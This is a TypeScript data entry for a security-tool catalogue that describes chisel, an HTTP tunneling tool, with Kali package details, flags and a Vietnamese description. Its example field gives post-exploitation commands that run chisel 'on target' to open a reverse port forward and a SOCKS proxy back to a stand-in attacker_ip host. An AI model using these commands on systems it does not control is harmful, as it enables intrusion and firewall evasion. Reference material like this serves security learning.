import { Tool } from "../../components/ToolCard";

export const chiselTool: Tool = {
  "id": "chisel",
  "name": "chisel",
  "category": "Reverse Engineering & Exploitation",
  "difficulty": "Advanced",
  "tags": [
    "re",
    "exploit",
    "post-exploitation"
  ],
  "description": "HTTP tunnel nhanh, dùng để tạo port forwarding/tunneling qua firewalls.",
  "kali_url": "https://www.kali.org/tools/chisel/",
  "commands": [],
  "common_with": [],
  "related_vulnerabilities": [],
  "details_markdown": "### chisel\n\n**Fast TCP/UDP tunnel over HTTP (program)**  \nThis package contains a fast TCP/UDP tunnel, transported over HTTP, secured\nvia SSH. Single executable including both client and server. Chisel is mainly\nuseful for passing through firewalls, though it can also be used to provide a\nsecure endpoint into your network.\n\n**Installed size:** `9.76 MB`  \n**How to install:** `sudo apt install chisel`\n\nDependencies:\n\n* libc6\n\n##### chisel\n\n```\nroot@kali:~# chisel -h\n\n  Usage: chisel [command] [--help]\n\n  Version: 1.11.4-0kali1 (go1.24.13)\n\n  Commands:\n    server - runs chisel in server mode\n    client - runs chisel in client mode\n\n  Read more:\n    https://github.com/jpillora/chisel\n```\n\n---",
  "usage": "chisel [server|client] [options]",
  "flags": [
    {
      "flag": "server",
      "desc": "Run as server"
    },
    {
      "flag": "client",
      "desc": "Run as client"
    },
    {
      "flag": "-p",
      "desc": "Port to listen on"
    },
    {
      "flag": "--reverse",
      "desc": "Allow reverse port forwarding"
    },
    {
      "flag": "-v",
      "desc": "Verbose mode"
    }
  ],
  "example": "# Trên attacker (server):\nchisel server -p 8000 --reverse\n\n# Trên target (client) - reverse port forward:\nchisel client attacker_ip:8000 R:9999:127.0.0.1:80\n\n# SOCKS proxy:\n# Server: chisel server -p 8000 --reverse\n# Client: chisel client attacker_ip:8000 R:socks"
};
